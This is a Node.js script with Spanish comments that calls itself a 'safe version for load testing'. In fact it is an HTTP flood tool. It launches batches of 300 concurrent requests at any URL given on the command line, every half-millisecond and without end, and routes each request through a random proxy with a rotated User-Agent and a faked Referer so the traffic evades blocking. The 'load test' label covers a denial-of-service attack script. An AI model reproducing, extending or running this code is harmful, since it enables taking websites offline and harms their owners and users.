// paulwalker.js (versión segura para pruebas de carga)

// ------------------ DEPENDENCIAS ------------------
const axios = require("axios");
const HttpsProxyAgent = require("https-proxy-agent");
const fs = require("fs");

// ------------------ ARGUMENTOS ------------------
if (!process.argv[2]) {
    console.log("Uso: node cloud.js <url>");
    process.exit(1);
}

const target = process.argv[2];

// ------------------ ARCHIVOS ------------------

// proxies.txt
const proxies = fs.readFileSync("proxies.txt", "utf-8")
    .split("\n")
    .map(x => x.trim())
    .filter(x => x.length > 5);

// useragents.txt
const userAgents = fs.readFileSync("useragents.txt", "utf-8")
    .split("\n")
    .map(x => x.trim())
    .filter(x => x.length > 5);

// referers.txt (si no existe, usa valores por defecto)
let referers = ["https://google.com", "https://bing.com"];
if (fs.existsSync("referers.txt")) {
    referers = fs.readFileSync("referers.txt", "utf-8")
        .split("\n")
        .map(x => x.trim())
        .filter(x => x.length > 5);
}

// ------------------ CONFIG ------------------
const CONCURRENCY = 300;     // Recomendado para pruebas reales
const INTERVAL_MS = 0.5;   // 1 segundo

// ------------------ HELPERS ------------------
function random(array) {
    return array[Math.floor(Math.random() * array.length)];
}

function randomProxy() {
    const p = random(proxies);
    return p.startsWith("http") ? p : `http://${p}`;
}

// ------------------ PETICIÓN ------------------
async function singleRequest() {
    const proxy = randomProxy();
    const agent = new HttpsProxyAgent(proxy);

    const ua = random(userAgents);
    const ref = random(referers);

    try {
        const res = await axios.get(target, {
            timeout: 8000,
            httpsAgent: agent,
            httpAgent: agent,
            headers: {
                "User-Agent": ua,
                "Referer": ref,
                "Accept": "*/*",
            },
        });

        console.log(`[OK] ${proxy} | UA:${ua.slice(0,40)} | ${res.status}`);
    } catch (err) {
        console.log(`[ERR] ${proxy} → ${err.code || err.message}`);
    }
}

// ------------------ BATCH ------------------
async function runBatch() {
    const jobs = [];
    for (let i = 0; i < CONCURRENCY; i++) {
        jobs.push(singleRequest());
    }
    await Promise.all(jobs);
}

// ------------------ LOOP ------------------
console.log(`Iniciando pruebas a ${target}...`);
console.log(`Proxies: ${proxies.length} | UAs: ${userAgents.length} | Refs: ${referers.length}`);

setInterval(runBatch, INTERVAL_MS);




